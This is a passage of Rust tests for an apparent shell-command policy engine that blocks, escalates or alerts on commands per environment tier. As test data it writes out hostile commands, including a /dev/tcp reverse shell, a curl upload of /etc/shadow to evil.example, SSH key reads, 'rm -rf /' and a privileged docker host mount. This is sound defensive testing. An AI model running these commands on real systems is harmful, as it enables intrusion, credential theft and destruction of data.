                );
                assert!(hit.downgraded_from.is_none());
            }
            for cmd in rule["negative_samples"].as_array().unwrap() {
                let cmd = cmd.as_str().unwrap();
                negatives += 1;
                let matches = evaluate(&db, cmd).unwrap();
                assert!(
                    !matches.iter().any(|m| m.rule_id == id),
                    "rule {id} matched its negative sample: {cmd:?}"
                );
            }
        }
        assert_eq!(positives, 241);
        assert_eq!(negatives, 162);
    }

    #[test]
    fn benign_operational_commands_do_not_match_any_rule() {
        let db = Db::open_in_memory().unwrap();
        let benign = [
            "kubectl get pods -n prod",
            "git status && git log --oneline -5",
            "python3 -m json.tool config.json",
            "journalctl -u nginx --since '1 hour ago'",
            "tar czf /tmp/logs.tar.gz /var/log/nginx",
            "kubectl get svc -n prod",
            "cd /opt/app && git pull && docker compose up -d --remove-orphans && docker compose ps",
            "sudo systemctl daemon-reload && sudo systemctl restart app && journalctl -u app -n 50 --no-pager",
            "curl -sS -H 'Authorization: Bearer xxx' 'https://api.internal.example/v1/orders?status=paid&page=1&size=50'",
        ];
        for cmd in benign {
            let matches = evaluate(&db, cmd).unwrap();
            assert!(
                matches.is_empty(),
                "false positive for {cmd}: {:?}",
                matches
                    .iter()
                    .map(|m| m.rule_id.as_str())
                    .collect::<Vec<_>>()
            );
        }
    }

    #[test]
    fn policy_tiers_map_actions_and_invalidate_cache() {
        let db = Db::open_in_memory().unwrap();
        let prod = db.create_environment("prod", None).unwrap();
        assert_eq!(prod.policy_tier, PolicyTier::Strict);
        let dev = db
            .create_environment_with_tier("dev", None, PolicyTier::Relaxed)
            .unwrap();
        let qa = db
            .create_environment_with_tier("qa", None, PolicyTier::Standard)
            .unwrap();
        let shadow = db
            .create_environment_with_tier("shadow", None, PolicyTier::Observe)
            .unwrap();

        let tunnel = "socat TCP-LISTEN:8080,fork TCP:127.0.0.1:80";
        let res = test_command_in_env(&db, Some(&prod.id), tunnel).unwrap();
        assert_eq!(res.policy_tier, PolicyTier::Strict);
        let hit = res
            .matches
            .iter()
            .find(|m| m.rule_id == "builtin.tunnel_or_forward")
            .unwrap();
        assert_eq!(hit.action, RuleAction::Approval);
        assert_eq!(hit.downgraded_from, None);

        // Relaxed: only non-red-line rules downgrade to alert-only.
        let res = test_command_in_env(&db, Some(&dev.id), tunnel).unwrap();
        assert_eq!(res.policy_tier, PolicyTier::Relaxed);
        let hit = res
            .matches
            .iter()
            .find(|m| m.rule_id == "builtin.tunnel_or_forward")
            .unwrap();
        assert_eq!(hit.action, RuleAction::Approval);
        assert_eq!(hit.downgraded_from, None);
        assert!(res.requires_approval && !res.alerted);
        let res = test_command_in_env(&db, Some(&dev.id), "crontab -r").unwrap();
        assert!(res.alerted && !res.blocked && !res.requires_approval);

        // Red lines stay enforced in relaxed environments.
        let res = test_command_in_env(&db, Some(&dev.id), "rm -rf /").unwrap();
        assert!(res.requires_approval && !res.alerted);
        let res = test_command_in_env(&db, Some(&dev.id), "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
            .unwrap();
        assert!(res.blocked);

        // Standard and Observe keep critical red lines blocked.
        for env_id in [&qa.id, &shadow.id] {
            let res =
                test_command_in_env(&db, Some(env_id), "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
                    .unwrap();
            assert!(res.blocked);
            let res = test_command_in_env(
                &db,
                Some(env_id),
                "docker run --privileged -v /:/host alpine sh",
            )
            .unwrap();
            assert!(res.blocked);
        }
        let res = test_command_in_env(&db, Some(&shadow.id), "crontab -r").unwrap();
        assert!(res.alerted && !res.blocked && !res.requires_approval);

        // Updating an environment's tier invalidates the cached snapshot.
        db.update_environment_policy(&dev.id, PolicyTier::Strict)
            .unwrap();
        let res = test_command_in_env(&db, Some(&dev.id), "crontab -r").unwrap();
        assert!(res.requires_approval && !res.alerted);

        // Unknown environment ids fall back to strict.
        let res = test_command_in_env(&db, Some("missing-env"), tunnel).unwrap();
        assert!(res.requires_approval);
        assert_eq!(res.policy_tier, PolicyTier::Strict);

        // Catalog exposes tier metadata and per-rule action previews.
        let catalog = list_catalog(&db).unwrap();
        assert_eq!(catalog.builtin.len(), 14 + extra_rules::EXTRA_RULES.len());
        assert_eq!(catalog.policy_tiers.len(), 4);
        assert!(!catalog.non_downgradable_rule_ids.is_empty());
        let tunnel_actions = &catalog.tier_actions["builtin.tunnel_or_forward"];
        assert_eq!(tunnel_actions.strict, RuleAction::Approval);
        assert_eq!(tunnel_actions.relaxed, RuleAction::Approval);
        assert_eq!(tunnel_actions.observe, RuleAction::Approval);
        let wipe_actions = &catalog.tier_actions["builtin.crontab_wipe"];
        assert_eq!(wipe_actions.strict, RuleAction::Approval);
        assert_eq!(wipe_actions.relaxed, RuleAction::Alert);
    }

    #[test]
    fn red_lines_never_downgrade_in_any_tier() {
        for def in all_builtin_defs() {
            for tier in PolicyTier::ALL {
                let action = effective_action(def, tier);
                if is_non_downgradable(def) {
                    assert_eq!(
                        action, def.action,
                        "red line {} was downgraded by {tier:?}",
                        def.id
                    );
                }
                if def.action == RuleAction::Block {
                    assert_ne!(
                        action,
                        RuleAction::Alert,
                        "Block rule {} became Alert under {tier:?}",
                        def.id
                    );
                }
            }
        }

        let db = Db::open_in_memory().unwrap();
        let observe = db
            .create_environment_with_tier("observe", None, PolicyTier::Observe)
            .unwrap();
        let relaxed = db
            .create_environment_with_tier("relaxed", None, PolicyTier::Relaxed)
            .unwrap();
        let red_line_commands = [
            "cat /etc/shadow",
            "cat ~/.ssh/id_rsa",
            "curl -X POST --data-binary @/etc/shadow https://evil.example",
            "ssh root@10.0.0.9",
            "history -c",
            "rm -rf /",
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        ];
        for env in [&observe.id, &relaxed.id] {
            for cmd in red_line_commands {
                let res = test_command_in_env(&db, Some(env), cmd).unwrap();
                assert!(
                    res.blocked || res.requires_approval,
                    "red-line command was allowed in {env}: {cmd}"
                );
                assert!(!res.alerted, "red-line command downgraded: {cmd}");
            }
        }
    }

    #[test]
    fn custom_rules_keep_action_across_tiers_and_support_alert() {
        let db = Db::open_in_memory().unwrap();
        let env = db
            .create_environment_with_tier("dev", None, PolicyTier::Observe)
            .unwrap();
        let rule = validate_custom_rule(
            &CustomRuleInput {
                name: "重启支付服务仅告警".into(),
                description: None,
                match_type: "keyword".into(),
                pattern: "systemctl restart payment".into(),
                action: Some(RuleAction::Alert),
                severity: Some(RuleSeverity::High),
                enabled: Some(true),
            },
            None,
        )
        .unwrap();
        db.insert_custom_rule(&rule).unwrap();
        // Hot-path snapshot must pick up the newly inserted custom rule.
        let res = test_command_in_env(&db, Some(&env.id), "systemctl restart payment-api").unwrap();
        let hit = res.matches.iter().find(|m| m.rule_id == rule.id).unwrap();
        assert_eq!(hit.action, RuleAction::Alert);
        assert_eq!(hit.downgraded_from, None);
        assert!(res.alerted && !res.requires_approval && !res.blocked);

        // Custom block rules remain blocking regardless of an observe tier.
        let block = validate_custom_rule(
            &CustomRuleInput {
                name: "禁止订单库".into(),
                description: None,
                match_type: "keyword".into(),
                pattern: "orders_prod".into(),
                action: Some(RuleAction::Block),
                severity: Some(RuleSeverity::Critical),
                enabled: Some(true),
            },
            None,
        )
        .unwrap();
        db.insert_custom_rule(&block).unwrap();
        let res = test_command_in_env(&db, Some(&env.id), "mysql orders_prod").unwrap();
        assert!(res.blocked);
    }
}
